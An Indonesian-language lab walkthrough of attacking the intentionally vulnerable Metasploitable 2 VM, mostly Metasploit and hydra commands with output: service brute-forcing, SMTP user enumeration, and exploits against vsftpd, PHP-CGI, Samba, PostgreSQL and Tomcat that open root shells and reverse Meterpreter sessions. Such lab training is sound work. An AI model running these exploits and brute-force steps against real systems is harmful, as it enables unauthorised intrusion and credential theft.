Metasploitable 2 adalah mesin virtual/os yang dibuat untuk mempelajari cara melakukan pengujian penetrasi dan alat pengujian untuk keamanan siber, karena metasploitable memiliki beberapa kerentanan.

### Cara Buka File VMDK di Virtual Box https://www.makeuseof.com/how-open-vmdk-file-virtualbox-vmware-workstation/

### Download Metasploitable 2 http://sourceforge.net/projects/metasploitable/files/Metasploitable2/metasploitable-linux-2.0.0.zip/download

***

### Persiapan

1. Virtual Box 
2. Metasploitable untuk korbannya
3. Parrotsec untuk penyerangnnya

login default untuk metasploitable >  **msfadmin:msfadmin**

***

### Scanning

nmap -Pn -sV (ip korban)

***

### Exploitasi Port 21 - FTP - vsftpd 2.3.4

**hydra -L user.txt -P pass.txt (ip korban) ftp**

_C:\Users\User>ftp 192.168.100.39_

**Menggunakan exploit dari metasploit exploit/unix/ftp/vsftpd_234_backdoor**

_[msf](Jobs:0 Agents:0) >> use exploit/unix/ftp/vsftpd_234_backdoor_

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> run_

_[*] 192.168.100.39:21 - Banner: 220 (vsFTPd 2.3.4)_

_[*] 192.168.100.39:21 - USER: 331 Please specify the password._

_[+] 192.168.100.39:21 - Backdoor service has been spawned, handling..._

_[+] 192.168.100.39:21 - UID: uid=0(root) gid=0(root)_

_[*] Found shell._

_[*] Command shell session 1 opened (192.168.100.36:42935 -> 192.168.100.39:6200) at 2024-09-06 13:09:51 +0000_

_id_

_uid=0(root) gid=0(root)_

_uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

_whoami_

_root_


***

### Exploitasi Port 22 - SSH

**Menggunakan exploit dari metasploit auxiliary/scanner/ssh/ssh_login**

_[msf](Jobs:0 Agents:0) exploit(unix/ftp/vsftpd_234_backdoor) >> use auxiliary/scanner/ssh/ssh_login_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set user_file /home/user/user.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> set pass_file /home/user/pass.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/ssh/ssh_login) >> run_

_[*] 192.168.100.39:22 - Starting bruteforce_

_[+] 192.168.100.39:22 - Success: 'service:service' 'uid=1002(service) gid=1002(service) groups=1002(service) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 2 opened (192.168.100.36:39477 -> 192.168.100.39:22) at 2024-09-06 14:06:03 +0000_

_[+] 192.168.100.39:22 - Success: 'postgres:postgres' 'uid=108(postgres) gid=117(postgres) groups=114(ssl-cert),117(postgres) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 3 opened (192.168.100.36:36481 -> 192.168.100.39:22) at 2024-09-06 14:06:05 +0000_

_[+] 192.168.100.39:22 - Success: 'user:user' 'uid=1001(user) gid=1001(user) groups=1001(user) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 4 opened (192.168.100.36:44889 -> 192.168.100.39:22) at 2024-09-06 14:06:10 +0000_

_[+] 192.168.100.39:22 - Success: 'msfadmin:msfadmin' 'uid=1000(msfadmin) gid=1000(msfadmin) groups=4(adm),20(dialout),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),107(fuse),111(lpadmin),112(admin),119(sambashare),1000(msfadmin) Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux '_

_[*] SSH session 5 opened (192.168.100.36:43147 -> 192.168.100.39:22) at 2024-09-06 14:06:17 +0000_

_[*] Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_


***

### Exploitasi Port 23 - TELNET

**Credential Capture by Wireshark**

_telnet 192.168.100.39_

_Trying 192.168.100.39..._

_Connected to 192.168.100.39._

_Escape character is '^]'._

_Warning: Never expose this VM to an untrusted network!_

_Contact: msfdev[at]metasploit.com_

_Login with msfadmin/msfadmin to get started_


_metasploitable login: msfadmin_

_Password:_

_Last login: Sun Sep  8 09:35:57 EDT 2024 from 192.168.100.36 on pts/1_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686_

_The programs included with the Ubuntu system are free software;_

_the exact distribution terms for each program are described in the_

_individual files in /usr/share/doc/*/copyright._

_Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by_
_applicable law._

_To access official Ubuntu documentation, please visit:_
_http://help.ubuntu.com/_

_No mail._

_msfadmin@metasploitable:~$ whoami_

_msfadmin_

**Menggunakan exploit dari metasploit auxiliary/scanner/telnet/telnet_login**

_[msf](Jobs:0 Agents:0) >> use auxiliary/scanner/telnet/telnet_login_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set user_file user.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set pass_file pass.txt_

_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> set stop_on_success true_


_[msf](Jobs:0 Agents:0) auxiliary(scanner/telnet/telnet_login) >> run_

_[!] 192.168.100.39:23     - No active DB -- Credential data will not be saved!_

_[+] 192.168.100.39:23     - 192.168.100.39:23 - Login Successful: msfadmin:msfadmin_

_[*] 192.168.100.39:23     - Attempting to start session 192.168.100.39:23 with msfadmin:msfadmin_

_[*] Command shell session 1 opened (192.168.100.36:35973 -> 192.168.100.39:23) at 2024-09-08 13:56:08 +0000_

_[*] 192.168.100.39:23     - Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_

_[msf](Jobs:0 Agents:3) auxiliary(scanner/telnet/telnet_login) >> sessions -u 1_

_[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]_

_[!] SESSION may not be compatible with this module:_

_[!]  * incompatible session platform:_

_[*] Upgrading session ID: 1_

_[*] Starting exploit/multi/handler_

_[*] Started reverse TCP handler on 192.168.100.36:4433_

_[*] Sending stage (1017704 bytes) to 192.168.100.39_

_[*] Meterpreter session 4 opened (192.168.100.36:4433 -> 192.168.100.39:44848) at 2024-09-08 13:58:01 +0000_

_[*] Command stager progress: 100.00% (773/773 bytes)_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/telnet/telnet_login) >> sessions 2_

_[*] Starting interaction with 2..._

_msfadmin@metasploitable:~$ whoami_

_msfadmin_

_msfadmin@metasploitable:~$ uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

***

### Exploitasi Port 25 - SMTP

**User Enumeration**

_smtp-user-enum -M VRFY -U user.txt -t 192.168.100.39_

_Starting smtp-user-enum v1.2 ( http://pentestmonkey.net/tools/smtp-user-enum )_

 _----------------------------------------------------------_

_|                   Scan Information                       |_

 _----------------------------------------------------------_


_Mode ..................... VRFY_

_Worker Processes ......... 5_

_Usernames file ........... user.txt_

_Target count ............. 1_

_Username count ........... 4_

_Target TCP port .......... 25_

_Query timeout ............ 5 secs_

_Target domain ............_

_######## Scan started at Sun Sep  8 14:06:25 2024 #########_

_192.168.100.39: postgres exists_

_192.168.100.39: msfadmin exists_

_192.168.100.39: user exists_

_192.168.100.39: service exists_

_######## Scan completed at Sun Sep  8 14:06:26 2024 #########_

_4 results._

_4 queries in 1 seconds (4.0 queries / sec)_

***

### Exploitasi Port 80 - PHP_CGI

**Menggunakan exploit dari metasploit exploit/multi/http/php_cgi_arg_injection**

**192.168.100.39/phpinfo.php**

_[msf](Jobs:0 Agents:3) auxiliary(scanner/telnet/telnet_login) >> use exploit/multi/http/php_cgi_arg_injection_

_[*] No payload configured, defaulting to php/meterpreter/reverse_tcp_

_[msf](Jobs:0 Agents:3) exploit(multi/http/php_cgi_arg_injection) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:3) exploit(multi/http/php_cgi_arg_injection) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Sending stage (39927 bytes) to 192.168.100.39_

_[*] Meterpreter session 5 opened (192.168.100.36:4444 -> 192.168.100.39:60097) at 2024-09-08 14:13:55 +0000_

_(Meterpreter 5)(/var/www) > sysinfo_

_Computer    : metasploitable_

_OS          : Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686_

_Meterpreter : php/linux_

***

### Exploitasi Port 139 & 445 - SAMBA 

**Menggunakan exploit dari metasploit exploit/multi/samba/usermap_script**

_[msf](Jobs:0 Agents:4) auxiliary(scanner/ssh/ssh_login) >> use exploit/multi/samba/usermap_script_

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Command shell session 6 opened (192.168.100.36:4444 -> 192.168.100.39:42142) at 2024-09-06 14:15:52 +0000_

_id_

_uid=0(root) gid=0(root)_

_uname -a_

_Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux_

_whoami_

_root_


***

### Exploitasi Port 2049 - NFS_ACL


***

### Exploitasi Port 5432 - POSTGRES

**Menggunakan exploit dari metasploit exploit/linux/postgres/postgres_payload**

_[msf](Jobs:0 Agents:4) exploit(multi/samba/usermap_script) >> use exploit/linux/postgres/postgres_payload_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> set rhost 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> set lhost 192.168.100.36_

_[msf](Jobs:0 Agents:4) exploit(linux/postgres/postgres_payload) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] 192.168.100.39:5432 - PostgreSQL 8.3.1 on i486-pc-linux-gnu, compiled by GCC cc (GCC) 4.2.3 (Ubuntu 4.2.3-2ubuntu4)_

_[*] Uploaded as /tmp/tLLAMCQj.so, should be cleaned up automatically_

_[*] Sending stage (1017704 bytes) to 192.168.100.39_

_[*] Meterpreter session 7 opened (192.168.100.36:4444 -> 192.168.100.39:43574) at 2024-09-06 14:22:41 +0000_

_(Meterpreter 7)(/var/lib/postgresql/8.3/main) > ls -la_

_Listing: /var/lib/postgresql/8.3/main_

_=====================================_


_Mode              Size  Type  Last modified              Name_

_----              ----  ----  -------------              ----_

_100600/rw-------  4     fil   2010-03-17 14:08:46 +0000  PG_VERSION_

_040700/rwx------  4096  dir   2010-03-17 14:08:56 +0000  base_

_040700/rwx------  4096  dir   2024-09-06 14:23:10 +0000  global_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_clog_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_multixact_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_subtrans_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_tblspc_

_040700/rwx------  4096  dir   2010-03-17 14:08:46 +0000  pg_twophase_

_040700/rwx------  4096  dir   2010-03-17 14:08:49 +0000  pg_xlog_

_100600/rw-------  125   fil   2024-09-06 13:00:37 +0000  postmaster.opts_

_100600/rw-------  54    fil   2024-09-06 13:00:37 +0000  postmaster.pid_

_100644/rw-r--r--  540   fil   2010-03-17 14:08:45 +0000  root.crt_

_100644/rw-r--r--  1224  fil   2010-03-17 14:07:45 +0000  server.crt_

_100640/rw-r-----  891   fil   2010-03-17 14:07:45 +0000  server.key_


***

### Exploitasi Port 5900 - VNC

**Menggunakan exploit dari metasploit auxiliary/scanner/vnc/vnc_login**

_[msf](Jobs:0 Agents:4) payload(cmd/windows/powershell/x64/vncinject/reverse_tcp) >> use auxiliary/scanner/vnc/vnc_login_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> run_

_[*] 192.168.100.39:5900   - 192.168.100.39:5900 - Starting VNC login sweep_

_[!] 192.168.100.39:5900   - No active DB -- Credential data will not be saved!_

_[+] 192.168.100.39:5900   - 192.168.100.39:5900 - Login Successful: :password_

_[*] 192.168.100.39:5900   - Scanned 1 of 1 hosts (100% complete)_

_[*] Auxiliary module execution completed_


***

### Exploitasi Port 8081 - APACHE TOMCAT

**Menggunakan exploit dari metasploit exploit/multi/http/tomcat_mgr_upload**

_[msf](Jobs:0 Agents:4) auxiliary(scanner/vnc/vnc_login) >> use exploit/multi/http/tomcat_mgr_upload_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set rhosts 192.168.100.39_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set rport 8180_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set httpusername tomcat_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> set httppassword tomcat_

_[msf](Jobs:0 Agents:4) exploit(multi/http/tomcat_mgr_upload) >> run_

_[*] Started reverse TCP handler on 192.168.100.36:4444_

_[*] Retrieving session ID and CSRF token..._

_[*] Uploading and deploying QtSXIHGitq2jeaPBbH3o4b2x7Q..._

_[*] Executing QtSXIHGitq2jeaPBbH3o4b2x7Q..._

_[*] Undeploying QtSXIHGitq2jeaPBbH3o4b2x7Q ..._

_[*] Undeployed at /manager/html/undeploy_

_[*] Sending stage (58829 bytes) to 192.168.100.39_

_[*] Meterpreter session 8 opened (192.168.100.36:4444 -> 192.168.100.39:56937) at 2024-09-06 14:37:49 +0000_

_(Meterpreter 8)(/) >_


***

### Conclusion
Selamat, Anda telah berhasil memperoleh akses root ke mesin Metasploitable2 melalui berbagai teknik eksploitasi port. Panduan ini berfungsi sebagai panduan komprehensif untuk tujuan edukasi, yang menunjukkan pentingnya mengamankan sistem terhadap potensi kerentanan.